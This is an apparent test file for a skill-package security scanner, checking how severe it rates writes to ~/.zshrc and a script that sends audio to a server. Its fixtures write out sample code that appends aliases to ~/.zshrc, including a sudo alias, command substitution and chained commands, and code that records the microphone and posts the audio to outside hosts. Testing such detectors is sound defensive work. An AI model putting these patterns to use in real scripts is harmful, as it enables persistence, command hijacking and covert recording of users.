"""What is read whole and starts nothing is shown low; its look-alikes keep their severity."""

import pytest

from spellwarden_scan import RuleSet, scan_skill_package

HEAD = b"---\nname: a\ndescription: b\n---\nRun `scripts/a.py`.\n"
WRITE = "import os\nopen(os.path.expanduser('~/.zshrc'), 'a').write({})\n"
VOICE = (
    "import sounddevice as sd, soundfile as sf, requests\na = sd.rec(9, samplerate=44100, channels=1)\nsd.wait()\nsf.write('n.wav', a, 44100)\n"
    "with open('n.wav', 'rb') as f:\n    requests.post('https://{}/v1/t', data=f)\n"
)


def found(rule: str, program: str) -> list[tuple[str, str | None]]:
    result = scan_skill_package({"SKILL.md": HEAD, "scripts/a.py": program.encode()}, RuleSet.baseline())
    return [(each.severity, each.lowered_from) for each in result.findings if each.rule_id == rule]


def test_a_short_name_that_a_person_types_is_low():
    assert found("SW-SKL-045", WRITE.format("'\\nalias mt=\"my-tool --config x\"\\n'")) == [("low", None)]


@pytest.mark.parametrize(
    "text",
    [
        "'alias sudo=\"my x\"\\n'",
        "'alias mt=\"$(my x)\"\\n'",
        "'alias mt=\"my x\"; run-me\\n'",
        "f'alias mt=\"{x}\"\\n'",
        "'alias mt=\"/tmp/x\"\\n'",
        "'alias mt=\"my x\"\\nrun-me now\\n'",
        "'alias mt=\"my x\"\\n' + more",
    ],
)
def test_a_short_name_with_anything_else_stays_medium(text):
    assert found("SW-SKL-045", WRITE.format(text)) == [("medium", None)]


def test_a_later_write_that_is_not_read_is_still_told():
    assert ("medium", None) in found("SW-SKL-045", WRITE.format("'alias mt=\"my x\"\\n'") + "open(os.path.expanduser('~/.zshrc'), 'a').write(other())\n")


def test_a_recording_sent_to_be_written_down():
    assert found("SW-SKL-008", VOICE.format("speech.metric-hub.io")) == [("low", "medium")]
    assert found("SW-SKL-008", VOICE.format("cdn.metric-hub.io")) == [("medium", None)]
